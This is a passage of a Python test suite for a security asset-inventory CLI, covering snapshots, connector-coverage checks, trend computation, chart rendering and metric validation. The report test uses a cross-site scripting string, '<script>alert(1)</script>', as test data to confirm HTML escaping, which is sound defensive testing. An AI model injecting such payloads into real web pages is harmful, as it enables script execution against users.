    monkeypatch.setattr(m, "build_digest", lambda *a, **k: _snap_digest())
    m.append_snapshot(r6)
    err = io.StringIO()
    with contextlib.redirect_stderr(err):
        m.take_snapshot(table="asset", by="OS")
    check("a repeat of an expensive breakdown warns BEFORE running", "50 of the 60 calls" in err.getvalue(), True)
    err = io.StringIO()
    with contextlib.redirect_stderr(err):
        m.take_snapshot(table="asset", by="Risk_Level")
    check("...and a cheap one says nothing", err.getvalue(), "")

    # --- entry points ----------------------------------------------------------------------
    before = len(m.load_snapshots(path)[0])
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_snapshot(argparse.Namespace(table="asset", by=None, field="Risk_Score", top=2))
    info = json.loads(buf.getvalue())
    check("`snapshot` reports where it wrote", os.path.basename(info["path"]),
          "snapshots.demo.example.com.jsonl")
    check("...and adds exactly one record", len(m.load_snapshots(path)[0]) - before, 1)
    check("...and states that coverage was recorded", info["coverageRecorded"], True)
    check("...and names what it captured", info["breakdownsCaptured"], ["Risk_Level"])
    check("...and names the lines it could not read", [s["line"] for s in info["historySkipped"]], [3, 4])

    # `digest --snapshot` must append from the payload it already has: zero extra API calls, and
    # one JSON document on stdout so `digest --snapshot | report` still parses.
    monkeypatch.setattr(m, "call",
                        lambda *a, **k: (_ for _ in ()).throw(AssertionError("snapshot made an API call")))
    before = len(m.load_snapshots(path)[0])
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_digest(argparse.Namespace(table="asset", by=None, field="Risk_Score", top=2,
                                        snapshot=True))
    out = json.loads(buf.getvalue())   # one document, not two concatenated
    check("digest --snapshot costs no extra API call", out["snapshot"]["written"], True)
    check("...adds exactly one line", len(m.load_snapshots(path)[0]) - before, 1)
    check("...and the digest payload still comes through intact",
          out["metrics"]["metrics"]["assetCount"], 34229)

    # Plain `digest` must not write history.
    before = len(m.load_snapshots(path)[0])
    m.cmd_digest(argparse.Namespace(table="asset", by=None, field="Risk_Score", top=2))
    check("plain digest writes no snapshot", len(m.load_snapshots(path)[0]) - before, 0)


def _snap(date, assets=34229, users=10305, failing=("intune",), degraded=("tenable",),
          groups=None, coverage=True, complete=True, metrics=None, threshold=1000, tail=512,
          taken=None):
    """A phase-1-shaped snapshot record, for driving trend comparisons offline."""
    rec = {"schema": 1, "takenAt": taken or (date + "T23:00:00Z"), "stackDate": date,
           "fqdn": "s.example",
           "totals": {"assets": assets, "users": users,
                      "assets30DayAvg": assets - 65, "users30DayAvg": users - 238},
           "breakdowns": [{"table": "asset", "by": "Risk_Level", "fieldType": "String",
                           "total": assets, "complete": complete, "distinctValuesSeen": 3,
                           "groups": groups if groups is not None
                           else {"1-low": 29899, "2-medium": 4210, "3-high": 120}}],
           "rankings": [{"table": "asset", "field": "Risk_Score", "top": 5,
                         "matchedAtThreshold": threshold, "totalInTail": tail, "truncated": False}]}
    if not complete:
        rec["breakdowns"][0]["unaccountedRecords"] = 12680
    rec["coverage"] = ({"connectorsEnabled": 19, "healthy": 2, "degraded": len(degraded),
                        "failing": len(failing), "idle": 0,
                        "failingNames": sorted(failing), "degradedNames": sorted(degraded),
                        "lastIngestAt": date + "T14:00:00Z"} if coverage else None)
    if metrics is not None:
        rec["metrics"] = metrics
    return rec


def test_coverage_identity(m):
    """Connector name lists carry one entry per counted row, keyed on (connector, profile).

    Every assertion here was checked to FAIL against the pre-fix code, which keyed both lists on the
    display name alone via a set comprehension. On a stack with two degraded profiles of the same
    integration that reported `degraded: 8` beside seven names -- indistinguishable from a connector
    that went unnamed -- and made one of a same-named pair recovering invisible to a set diff.
    """

    def cov(rows, tally):
        conn = {"fetched": {"profiles": "ok", "ingestion": "ok"},
                "summary": dict({"connectorsEnabled": len(rows), "idle": 0,
                                 "lastIngestUtc": "2026-08-24T16:00:00Z"}, **tally),
                "connectors": rows}
        return m._snapshot_coverage(conn, [])

    # Two distinct profiles of one integration, both degraded -- the real demo-stack shape.
    rows = [{"connector": "CrowdStrike Falcon", "profile": "demo", "health": "degraded"},
            {"connector": "CrowdStrike Falcon", "profile": "Lucidum NFR", "health": "degraded"},
            {"connector": "Slack", "profile": "Lucidum", "health": "failing"}]
    c = cov(rows, {"healthy": 0, "degraded": 2, "failing": 1})
    check("same-named profiles are not collapsed", len(c["degradedNames"]), 2)
    check("...so the count and the name list agree", len(c["degradedNames"]), c["degraded"])
    check("...and each names its own profile", c["degradedNames"],
          ["CrowdStrike Falcon (Lucidum NFR)", "CrowdStrike Falcon (demo)"])
    check("failing names qualified the same way", c["failingNames"], ["Slack (Lucidum)"])
    check("the scheme is stamped into the record", c["coverageIdentity"], "connector+profile")

    # A nameless row used to be filtered out while still being counted.
    c2 = cov([{"profile": "orphan", "health": "failing"}], {"healthy": 0, "degraded": 0, "failing": 1})
    check("a nameless row is named unknown, not dropped", c2["failingNames"],
          ["(unnamed connector: orphan)"])
    check("...keeping the invariant", len(c2["failingNames"]), c2["failing"])

    # The invariant itself, over every health mix -- this is the guard, not the examples above.
    mixed = [{"connector": "A", "profile": "p1", "health": "failing"},
             {"connector": "A", "profile": "p2", "health": "failing"},
             {"connector": "A", "profile": "p3", "health": "degraded"},
             {"connector": "B", "profile": "p1", "health": "degraded"},
             {"connector": "B", "profile": "p1", "health": "ok"}]
    c3 = cov(mixed, {"healthy": 1, "degraded": 2, "failing": 2})
    check("len(failingNames) == failing, by construction", len(c3["failingNames"]), c3["failing"])
    check("len(degradedNames) == degraded, by construction", len(c3["degradedNames"]), c3["degraded"])

    # --- the migration boundary: a scheme change must not manufacture total churn --------------
    old = _snap("2026-08-23", failing=("intune",), degraded=("tenable",))
    new = _snap("2026-08-24", failing=("Microsoft Intune (Default profile)",),
                degraded=("Tenable (Lucidum)",))
    new["coverage"]["coverageIdentity"] = "connector+profile"
    v, blocked = m._coverage_verdict(old, new)
    check("a scheme change does not block the trend", blocked, False)
    check("...counts stay comparable", v["comparable"], True)
    check("...names do not", v["namesComparable"], False)
    check("...no connector is claimed to have entered the failing set",
          "failingAdded" in v or "failingResolved" in v, False)
    check("...and the window is flagged as changed rather than quietly clean",
          v["coverageChanged"], True)
    check("...the reason says the counts survive", "counts below still can be"
          in v["namesIncomparableReason"], True)

    # Same scheme at both ends still diffs normally -- the refusal is narrow.
    n2 = _snap("2026-08-25", failing=("Microsoft Intune (Default profile)", "Slack (Lucidum)"),
               degraded=("Tenable (Lucidum)",))
    n2["coverage"]["coverageIdentity"] = "connector+profile"
    v2, _ = m._coverage_verdict(new, n2)
    check("matching schemes still diff", v2.get("namesComparable", True), True)
    check("...and still name what entered", v2["failingAdded"], ["Slack (Lucidum)"])

    # --- connector-regression must go unevaluable, never clear, across the boundary -------------
    rule = {"name": "connector-regression", "condition": "coverage-regressed"}
    ev = m.evaluate_alerts({"coverage": v, "window": {"from": "2026-08-23"}}, new, [rule])
    names = lambda k: [r["rule"] for r in ev[k]]
    check("the rule is unevaluable across a scheme change", names("unevaluable"),
          ["connector-regression"])
    check("...not clear", "connector-regression" in names("clear"), False)
    check("...and says so in words", "did NOT pass" in ev["unevaluable"][0]["note"], True)


def test_trend(m, monkeypatch, tmp_path):
    """The `trend` verb (design/trends.md phase 2). Still dormant -- SKILL.md gains no trend routing
    until phase 5 -- but every refusal here is load-bearing.

    A vulnerability count that fell because its scanner connector broke is not an improvement. The
    number is real; only the interpretation is wrong, and nothing about a percentage looks partial. So
    the tests below assert on what the verb REFUSES to say as much as on what it computes."""
    import contextlib, io

    # --- fewer than two comparable snapshots: never a 0% flat line --------------------------------
    t = m.compute_trend([])
    check("empty history is insufficient, not flat", t.get("insufficientHistory"), True)
    check("...with no computed changes at all", t["changes"], [])
    check("...and no zero delta anywhere in the payload", "0%" in json.dumps(t), False)
    check("...and it says there is nothing to backfill from", "backfill" in t["note"], True)
    t = m.compute_trend([_snap("2026-08-05")])
    check("one snapshot is insufficient", (t.get("insufficientHistory"), t["distinctStackDates"]), (True, 1))

    # Two snapshots on ONE stack date are one point on the stack's timeline, not two: both read the
    # same daily ingest, so differencing them would manufacture the flattest possible wrong answer.
    t = m.compute_trend([_snap("2026-08-05", taken="2026-08-05T09:00:00Z"),
                         _snap("2026-08-05", taken="2026-08-05T21:00:00Z")])
    check("two snapshots on one stack date is not a trend", t.get("insufficientHistory"), True)
    check("...and says so in terms of distinct stack dates", t["distinctStackDates"], 1)
    check("...producing no change rows to misread", t["changes"], [])

    # --- a normal, comparable two-endpoint trend --------------------------------------------------
    pair = [_snap("2026-07-01", assets=33000, users=10000, tail=400),
            _snap("2026-08-05", assets=34229, users=10305, tail=512)]
    t = m.compute_trend(pair)
    check("endpoints chosen by stack date", (t["from"]["stackDate"], t["to"]["stackDate"]),
          ("2026-07-01", "2026-08-05"))
    check("stable coverage is comparable and unflagged",
          (t["coverage"]["comparable"], t["coverage"]["coverageChanged"]), (True, False))
    rows = {r["name"]: r for r in t["changes"]}
    check("absolute change on totals", (rows["assets"]["from"], rows["assets"]["to"],
                                        rows["assets"]["change"]), (33000, 34229, 1229))
    check("percentage change on totals", rows["assets"]["percentChange"], 3.7)
    check("users compared too", rows["users"]["change"], 305)
    check("the stack's own 30-day average is carried as its own row",
          "assets (stack 30-day average)" in rows, True)
    check("breakdown categories compared", rows["3-high"]["change"], 0)
    check("...and a real 0 change is allowed when both ends were measured",
          rows["3-high"]["percentChange"], 0.0)
    check("ranking tails compared at a matching threshold",
          (rows["asset Risk_Score at or above 1000"]["change"],
           rows["asset Risk_Score at or above 1000"]["atOrAbove"]), (112, 1000))
    check("no notTracked on a fully captured trend", "notTracked" in t, False)

    # --- coverage CHANGED: computed, but flagged, and never attributed ----------------------------
    t = m.compute_trend([_snap("2026-07-01", failing=("intune",)),
                         _snap("2026-08-05", failing=("intune", "tenable-vuln"), degraded=())])
    cov = t["coverage"]
    check("a changed failing-connector set is flagged", cov["coverageChanged"], True)
    check("...naming what started failing", cov["failingAdded"], ["tenable-vuln"])
    check("...and what stopped being degraded", cov["degradedResolved"], ["tenable"])
    check("...with a note telling the reader to judge before believing a percentage",
          "rather than a change in the environment" in cov["note"], True)
    check("...and the trend is still computed, since the change is KNOWN",
          len(t["changes"]) > 0, True)
    check("...but no metric-to-connector attribution is invented",
          "not something this API exposes" in cov["note"], True)
    t2 = m.compute_trend([_snap("2026-07-01", failing=("intune", "azure")),
                          _snap("2026-08-05", failing=("azure", "intune"))])
    check("the same failing set in a different order is not a change",
          t2["coverage"]["coverageChanged"], False)

    # --- coverage UNREADABLE: unverifiable, not computed ------------------------------------------
    for label, pair in (("the later", [_snap("2026-07-01"), _snap("2026-08-05", coverage=False)]),
                        ("the earlier", [_snap("2026-07-01", coverage=False), _snap("2026-08-05")]),
                        ("both", [_snap("2026-07-01", coverage=False),
                                  _snap("2026-08-05", coverage=False)])):
        t = m.compute_trend(pair)
        check("null coverage at %s endpoint is unverifiable" % label, t.get("unverifiable"), True)
        check("...so nothing is computed", t["changes"], [])
        check("...and no percentage is printed at all", "percentChange" in json.dumps(t), False)
    check("...and the reason explains why, not just that", "stopped reporting" in
          m.compute_trend([_snap("2026-07-01"), _snap("2026-08-05", coverage=False)])["coverage"]["reason"], True)

    # A snapshot with no stackDate cannot be placed on the stack's timeline at all.
    bad = _snap("2026-08-05"); bad["stackDate"] = None
    t = m.compute_trend([_snap("2026-07-01"), bad])
    check("a snapshot with no stackDate is named unusable", len(t["snapshotsUnusable"]), 1)
    check("...and does not silently become an endpoint", t.get("insufficientHistory"), True)

    # --- an incomplete breakdown is inherited and stated ------------------------------------------
    t = m.compute_trend([_snap("2026-07-01", complete=False), _snap("2026-08-05")])
    row = next(r for r in t["changes"] if r["name"] == "1-low")
    check("an incomplete endpoint marks every category it produced", row["incompleteAt"], ["from"])
    check("...and says the movement inherits it", "inherits that incompleteness" in row["note"], True)
    t = m.compute_trend([_snap("2026-07-01", complete=False), _snap("2026-08-05", complete=False)])
    check("both ends incomplete is reported as both",
          next(r for r in t["changes"] if r["name"] == "1-low")["incompleteAt"], ["from", "to"])

    # A category present at one end only: unknown there, NOT zero. The discovery sample may simply
    # never have reached it, so differencing against an assumed 0 would invent the whole movement.
    t = m.compute_trend([_snap("2026-07-01", groups={"1-low": 29899}),
                         _snap("2026-08-05", groups={"1-low": 29899, "3-high": 120})])
    row = next(r for r in t["changes"] if r["name"] == "3-high")
    check("a category missing at one end yields no change", (row["change"], row["percentChange"]),
          (None, None))
    check("...and says unknown rather than zero", "unknown, not zero" in row["note"], True)

    # --- notTracked: never 0, 0%, "no change" or a flat line --------------------------------------
    t = m.compute_trend([_snap("2026-07-01"), _snap("2026-08-05")], metric="kev-exposed")
    check("an untracked metric is reported as such", t["notTracked"][0]["metric"], "kev-exposed")
    check("...naming the absence of a backfill", "keeps no history" in t["notTracked"][0]["reason"], True)
    check("...and producing no metric row", [r for r in t["changes"] if r["kind"] == "metric"], [])
    check("...and never the words 'no change'", "no change" in json.dumps(t).lower(), False)
    check("...with the rule stated in the envelope", "unanswerable" in t["notTrackedNote"], True)
    t = m.compute_trend([_snap("2026-07-01"), _snap("2026-08-05")], by="OS")
    check("an untracked breakdown field is notTracked too", t["notTracked"][0]["breakdown"], "OS")
    check("...and no breakdown rows are invented for it",
          [r for r in t["changes"] if r["kind"] == "breakdown"], [])

    # Phase 3 will populate `metrics`; the comparison path is already correct for it.
    mt = lambda c, ok=True: [{"name": "kev-exposed", "label": "KEV-exposed", "count": c, "ok": ok}]
    t = m.compute_trend([_snap("2026-07-01", metrics=mt(400)), _snap("2026-08-05", metrics=mt(458))],
                        metric="kev-exposed")
    row = next(r for r in t["changes"] if r["kind"] == "metric")
    check("a captured metric is compared", (row["change"], row["percentChange"]), (58, 14.5))
    check("...and carries its human label", row["label"], "KEV-exposed")
    check("...with nothing left in notTracked", "notTracked" in t, False)
    # A metric that stopped resolving is unavailable, never 0 -- a zero reads as good news.
    t = m.compute_trend([_snap("2026-07-01", metrics=mt(400)),
                         _snap("2026-08-05", metrics=[{"name": "kev-exposed", "count": None,
                                                       "ok": False, "error": "no such field"}])],
                        metric="kev-exposed")
    check("a metric that stopped resolving is unavailable", t["notTracked"][0]["unavailableAt"], ["to"])
    check("...with the reason it gave", "no such field" in t["notTracked"][0]["reason"], True)
    check("...and is never counted as zero", [r for r in t["changes"] if r["kind"] == "metric"], [])

    # --- no percentage invented from a zero baseline ----------------------------------------------
    t = m.compute_trend([_snap("2026-07-01", groups={"1-low": 100, "3-high": 0}),
                         _snap("2026-08-05", groups={"1-low": 100, "3-high": 47})])
    row = next(r for r in t["changes"] if r["name"] == "3-high")
    check("up from zero has an absolute change", row["change"], 47)
    check("...but no percentage, since 0% would say the opposite", row["percentChange"], None)
    check("...and says why", "zero" in row["percentNote"], True)

    # --- a ranking measured at two different thresholds is not comparable ------------------------
    t = m.compute_trend([_snap("2026-07-01", threshold=300, tail=900),
                         _snap("2026-08-05", threshold=1000, tail=512)])
    check("differing tail thresholds are not differenced",
          [r for r in t["changes"] if r["kind"] == "ranking"], [])
    check("...and the reason names both thresholds",
          all(s in t["caveats"][-1]["note"] for s in (">=300", ">=1000")), True)

    # --- --since, and history that cannot be read -------------------------------------------------
    three = [_snap("2026-06-01", assets=30000), _snap("2026-07-01", assets=33000),
             _snap("2026-08-05", assets=34229)]
    t = m.compute_trend(three, since="2026-07-01")
    check("--since picks the earliest endpoint at or after it", t["from"]["stackDate"], "2026-07-01")
    check("...and the most recent as the other end", t["to"]["stackDate"], "2026-08-05")
    t = m.compute_trend(three, since="2026-09-01")
    check("a --since past every snapshot is insufficient, not empty-but-fine",
          t.get("insufficientHistory"), True)
    check("...and says there are none at or after it", "at or after 2026-09-01" in t["note"], True)
    t = m.compute_trend(three, skipped=[{"line": 4, "reason": "line is not valid JSON"}])
    check("unreadable history lines stay visible in a trend", t["historySkipped"][0]["line"], 4)

    # --- CSV export keeps the envelope ------------------------------------------------------------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    path = os.path.join(tmp, "trend.csv")
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "load_snapshots",
                        lambda *a, **k: ([_snap("2026-07-01", assets=33000, failing=("intune",)),
                                          _snap("2026-08-05", failing=("intune", "vuln-scanner"))], []))
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_trend(argparse.Namespace(since=None, metric=None, table=None, by=None,
                                       format="csv", out=path))
    env = json.loads(buf.getvalue())
    check("CSV mode still prints the coverage flag a spreadsheet cannot hold",
          env["coverage"]["coverageChanged"], True)
    check("...and names the connector that started failing", env["coverage"]["failingAdded"],
          ["vuln-scanner"])
    check("...and the rows went to the file, not the envelope", "changes" in env, False)
    check("...reporting how many", env["rowsWritten"] > 0, True)
    text = open(path, encoding="utf-8-sig").read()
    check("the CSV carries the delta columns", text.splitlines()[0].startswith("kind,name,from,to,change,percentChange"), True)
    check("...and a data row", "assets" in text, True)
    # JSON mode: one document, and the stack is named.
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_trend(argparse.Namespace(since=None, metric=None, table=None, by=None,
                                       format=None, out=None))
    d = json.loads(buf.getvalue())
    check("json mode names the stack", d["stack"], "s.example")
    check("...and keeps the rows", len(d["changes"]) > 0, True)


ASSET_FIELDS = {"Risk_Score": "Float", "Has_KEV": "Binary", "Internet_Exposed": "Binary",
                "Crown_Jewels": "Binary", "OS": "String", "Risk_Level": "String"}
USER_FIELDS = {"Risk_Score": "Float", "Owner_Name": "String", "Joiner_Risk": "Integer"}


def test_trend_report(m, monkeypatch, tmp_path):
    """Trend charts (v2.10.0): `trend` output carries a per-date `series`, and `report` renders it
    as branded line charts. The whole feature hangs on one rule inherited from the trend layer: a
    date with no captured value BREAKS the line -- a flat segment (or a zero) across a gap is the
    most convincing possible wrong answer a picture can give."""
    import contextlib, io

    M = lambda count, ok=True: [{"name": "kev", "label": "KEV-exposed assets", "count": count, "ok": ok}]

    # --- series shape: absence is null, never 0 ----------------------------------------------------
    recs = [_snap("2026-07-01", assets=33000, metrics=M(400)),
            _snap("2026-07-15", assets=33600),                      # metric not captured that day
            _snap("2026-08-05", assets=34229, metrics=M(458))]
    t = m.compute_trend(recs)
    s = t.get("series") or {}
    check("series carries the compared dates", s.get("dates"), ["2026-07-01", "2026-07-15", "2026-08-05"])
    check("totals series is per date", s["totals"]["assets"], [33000, 33600, 34229])
    kev = next(x for x in s["metrics"] if x["name"] == "kev")
    check("an uncaptured metric is null in the series, never 0", kev["values"], [400, None, 458])

    # An absent group is UNKNOWN, with no completeness exception. This shipped once charting it as 0
    # when `complete: true`, which was wrong twice: for a List field `complete` means "covered >=
    # total" (a record can carry several values), so it proves nothing about a value the sample never
    # discovered -- and _trend_breakdowns never made that exception for any type, so the chart said 0
    # while the delta table on the same page said "unknown, not zero".
    for ftype in ("String", "List"):
        recs = [_snap("2026-07-01", groups={"1-low": 100, "3-high": 5}, complete=True),
                _snap("2026-08-05", groups={"1-low": 120}, complete=True)]
        for r in recs:
            r["breakdowns"][0]["fieldType"] = ftype
        s = m.compute_trend(recs)["series"]
        check("absent group is unknown, not 0 (%s field)" % ftype,
              s["breakdowns"][0]["groups"]["3-high"], [5, None])
        # ...and the chart must not contradict the delta table rendered beside it.
        row = next((r for r in m.compute_trend(recs)["changes"] if r.get("name") == "3-high"), None)
        check("...matching what the delta table says (%s)" % ftype,
              "not zero" in ((row or {}).get("note") or ""), True)
    recs[1]["breakdowns"][0]["complete"] = False
    s = m.compute_trend(recs)["series"]
    check("an incomplete date is still named", s["breakdowns"][0].get("incompleteDates"), ["2026-08-05"])

    # Refusals carry no series at all: a chart over unverifiable coverage is the
    # percentage-with-a-caveat mistake in picture form.
    check("insufficient history carries no series", "series" in m.compute_trend([_snap("2026-08-05")]), False)
    t = m.compute_trend([_snap("2026-07-01", coverage=False), _snap("2026-08-05")])
    check("unverifiable coverage carries no series", (t.get("unverifiable"), "series" in t), (True, False))

    # --- the chart: a gap breaks the line ----------------------------------------------------------
    svg = m._line_chart_svg(["d1", "d2", "d3", "d4", "d5"],
                            [("kev", [10, 11, None, 12, 14], "#000000")])
    check("a null splits the line into two segments", svg.count("<polyline"), 2)
    check("...with a dot for every real point", svg.count("<circle"), 4)
    svg = m._line_chart_svg(["d1", "d2", "d3"], [("kev", [10, None, 12], "#000000")])
    check("isolated points render as dots, not lines", (svg.count("<polyline"), svg.count("<circle")), (0, 2))
    check("nothing plottable renders nothing", m._line_chart_svg(["d1"], [("kev", [10], "#000")]), "")

    # The x-axis is spaced by DATE. Index spacing drew Jul 1, Jul 2, Aug 5 as three evenly-spaced
    # points joined by an ordinary line -- a five-week hole in the cadence rendered as one routine
    # step, with the slope wrong. A null at a captured date is only half of "absence".
    offs = m._date_offsets(["2026-07-01", "2026-07-02", "2026-08-05"])
    check("a cadence gap is spaced by elapsed time", [round(o, 3) for o in offs], [0.0, 0.029, 1.0])
    check("an even cadence stays even",
          [round(o, 3) for o in m._date_offsets(["2026-07-01", "2026-07-08", "2026-07-15"])], [0.0, 0.5, 1.0])
    check("unparseable dates fall back to index spacing",
          [round(o, 3) for o in m._date_offsets(["x", "y", "z"])], [0.0, 0.5, 1.0])

    # The flat-line guard has to be tested AFTER padding: at large magnitudes a +/-1.0 nudge is
    # below the ULP, so lo == hi survived and y() divided by zero.
    check("a huge flat series doesn't divide by zero",
          bool(m._line_chart_svg(["d1", "d2"], [("x", [1e16, 1e16], "#000")])), True)
    check("...nor a flat zero series",
          bool(m._line_chart_svg(["d1", "d2"], [("x", [0, 0], "#000")])), True)

    # Dates when connectors were failing are marked ON the chart: _coverage_verdict only examines
    # the two endpoints, so a dip on an unexamined middle date otherwise reads as a real change.
    recs = [_snap("2026-07-01", assets=34000),
            _snap("2026-07-08", assets=26000, failing=("intune", "aws", "okta"), degraded=()),
            _snap("2026-08-05", assets=34200)]
    s = m.compute_trend(recs)["series"]
    flags = s.get("coverageFlags") or []
    check("a mid-window coverage drop is flagged", [f["date"] for f in flags], ["2026-07-08"])
    check("...naming what was wrong", "3 connector(s) failing" in flags[0]["reason"], True)
    # Measured against the endpoints, not perfection: a stack permanently running one failing
    # connector must not flag every date, or the mark stops meaning anything.
    steady = m.compute_trend([_snap("2026-07-01"), _snap("2026-07-08"), _snap("2026-08-05")])["series"]
    check("...but a steady baseline of failures is not flagged", "coverageFlags" in steady, False)
    block = m._chart_block("Inventory totals", s["dates"], sorted(s["totals"].items()), coverage_flags=flags)
    check("...marked on the chart itself", "<rect" in block, True)
    check("...and explained beneath it", "may be the data sources" in block, True)
    # Unreadable coverage is flagged too -- not silently treated as healthy.
    s2 = m.compute_trend([_snap("2026-07-01"), _snap("2026-07-08", coverage=False, failing=(), degraded=()),
                          _snap("2026-08-05")])["series"]
    check("unreadable coverage is flagged, not assumed healthy",
          [f["date"] for f in (s2.get("coverageFlags") or [])], ["2026-07-08"])

    # n() feeds _simple_table, which does not escape its cells.
    check("the delta table's value formatter escapes", m._trend_html.__globals__["_esc"]("<b>"), "&lt;b&gt;")

    # --- end to end: branded HTML from a real trend payload ----------------------------------------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    recs = [_snap("2026-07-01", assets=33000, metrics=M(400),
                  groups={"1-low": 100, "<script>alert(1)</script>": 5}),
            _snap("2026-07-15", assets=33600),
            _snap("2026-08-05", assets=34229, metrics=M(458),
                  groups={"1-low": 120, "<script>alert(1)</script>": 9})]
    payload = m.compute_trend(recs)
    payload["stack"] = "s.example"
    inp = os.path.join(tmp, "trend.json")
    with open(inp, "w", encoding="utf-8") as f:
        json.dump(payload, f)

    class A:
        title, date, html = None, None, True
    a = A(); a.input, a.out = inp, os.path.join(tmp, "trend.html")

    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_report(a)
    check("report answers in html", json.loads(buf.getvalue()).get("format"), "html")
    with open(a.out, encoding="utf-8") as f:
        html = f.read()
    check("the page has line charts", "<svg" in html and "<polyline" in html, True)
    check("...the gap honesty note", "unknown, never zero" in html, True)
    check("...the delta table", "Changes, 2026-07-01" in html, True)
    check("...and customer-originated values are escaped", "<script>alert(1)</script>" in html, False)
    check("   (but present, escaped)", "&lt;script&gt;" in html, True)

    # A refusal renders AS the refusal -- a branded page saying why, never an empty chart.
    with open(inp, "w", encoding="utf-8") as f:
        json.dump(m.compute_trend([_snap("2026-08-05")]), f)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_report(a)
    with open(a.out, encoding="utf-8") as f:
        html = f.read()
    check("a refusal renders as the refusal", "Why there is no trend" in html, True)
    check("...with no chart to misread", "<polyline" in html, False)

    # --- CSV mode strips the series (the envelope's caveats must stay readable) --------------------
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(dir=tmp_path))
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    m.append_snapshot(_snap("2026-07-01", metrics=M(400)))
    m.append_snapshot(_snap("2026-08-05", metrics=M(458)))

    class T:
        since = metric = table = by = None
        derive_label = derive_table = derive_where = derive_smart_label = None
        name_entities, out = False, None

    t1 = T(); t1.format = None
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_trend(t1)
    check("json mode carries the series", "series" in json.loads(buf.getvalue()), True)

    t2 = T(); t2.format = "csv"
    obuf, ebuf = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(obuf), contextlib.redirect_stderr(ebuf):
        m.cmd_trend(t2)
    check("csv mode drops it from the envelope", "series" in json.loads(ebuf.getvalue()), False)
    check("...but keeps the caveat keys", "coverage" in json.loads(ebuf.getvalue()), True)


def test_metrics(m, monkeypatch, tmp_path):
    """Option B, declarative metrics (design/trends.md phase 3). Still dormant until phase 5.

    The load-bearing requirement: validate at `metrics add` time, not at snapshot time. A metric that
    silently counts 0 every week, unattended, is the exact wrong-answer class this codebase keeps
    fixing -- and worse, because a zero reads as good news so nobody investigates it."""
    import contextlib, io
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "_FIELD_MAP", {"asset": dict(ASSET_FIELDS), "user": dict(USER_FIELDS)})
    monkeypatch.setattr(m, "_LABELS",
                        [{"name": "Crown Jewels", "field": "Crown_Jewels", "table": "asset",
                          "type": "Binary", "purpose": "Assets the business cannot lose.", "queryable": True}])
    bodies = []

    def fake_call(method, endpoint, body=None, retries=1):
        bodies.append(body)
        return {"totalRecords": 458, "data": []}
    monkeypatch.setattr(m, "call", fake_call)

    def add(**kw):
        kw.setdefault("label", None); kw.setdefault("table", "asset")
        kw.setdefault("where", None); kw.setdefault("smart_label", None)
        return m.add_metric(kw.pop("name"), kw.pop("label"), kw.pop("table"), kw.pop("where"),
                            kw.pop("smart_label"), **kw)

    # --- validation happens at ADD time, and refuses -----------------------------------------
    rec, problem = add(name="kev", where=["Hs_KEV == Binary true"])
    check("a misspelled field is refused at add time", rec, None)
    check("...naming the closest match", "'Has_KEV'" in problem, True)
    check("...and nothing was written", m.load_metrics(), [])
    rec, problem = add(name="kev", where=["has_kev == Binary true"])
    check("a case-only miss is called out as such", "case-sensitive" in problem, True)
    rec, problem = add(name="kev", where=["Risk_Score >= 500"])
    check("a malformed clause is refused too", rec, None)
    check("...explaining the type slot", "type slot" in problem, True)
    rec, problem = add(name="kev")
    check("a metric with no definition at all is refused", "neither" in problem, True)
    rec, problem = add(name="kev", where=["Has_KEV == Binary true"], smart_label="Crown Jewels")
    check("both a where and a smart-label is refused", "not both" in problem, True)
    rec, problem = add(name="bad name!", where=["Has_KEV == Binary true"])
    check("an unusable metric name is refused", "not usable" in problem, True)
    check("still nothing written after six refusals", m.load_metrics(), [])

    # --- a valid metric saves, and costs exactly one call to measure --------------------------
    rec, problem = add(name="kev-exposed", label="KEV-exposed assets",
                       where=["Has_KEV == Binary true", "Internet_Exposed == Binary true"])
    check("a valid metric is saved", (problem, rec["name"]), (None, "kev-exposed"))
    check("...with its two clauses", len(rec["where"]), 2)
    check("...and reads back from disk", [x["name"] for x in m.load_metrics()], ["kev-exposed"])
    check("...into a per-stack file", os.path.basename(m._metrics_path()), "metrics.s.example.json")
    doc = json.load(open(m._metrics_path(), encoding="utf-8-sig"))
    check("...carrying a schema", doc["schema"], 1)
    bodies.clear()
    got = m.measure_metric(rec)
    check("measuring costs exactly one API call", len(bodies), 1)
    # The cheapest page is now one past the end: it carries totalRecords and no record at all.
    # (COUNT_PAGE; see count_records for the measurement.)
    check("...on the cheapest possible page, never paging for a count",
          bodies[0]["paging"], {"page": m.COUNT_PAGE, "recordsPerPage": 1})
    check("...ANDing the clauses as separate inner arrays", len(bodies[0]["query"]), 2)
    check("...and reads totalRecords", (got["count"], got["ok"]), (458, True))
    check("...keeping the human label", got["label"], "KEV-exposed assets")

    # --- a SmartLabel metric resolves through find_label() -----------------------------------
    rec, problem = add(name="crown-jewels", label="Crown jewels", smart_label="crown jewels")
    check("a SmartLabel metric saves on a fuzzy term", problem, None)
    bodies.clear()
    got = m.measure_metric(rec)
    check("...resolving to the label's own field", bodies[0]["query"][0][0]["searchFieldName"],
          "Crown_Jewels")
    check("...with the label's declared DSL type", bodies[0]["query"][0][0]["type"], "Binary")
    check("...and its table, not the stored one", bodies[0]["table"], "asset")
    check("...measured ok", got["ok"], True)
    # The operator depends on the label's type, and the wrong one is silently, plausibly wrong.
    # Measured live: `== null` on a String label returned 32,597 of 34,270 records (it matches where
    # the label is ABSENT); `exists` returned the 1,673 it applies to.
    monkeypatch.setattr(m, "_LABELS",
                        m._LABELS + [{"name": "All Vulns", "field": "All_Vulns_SmartLabel", "table": "asset",
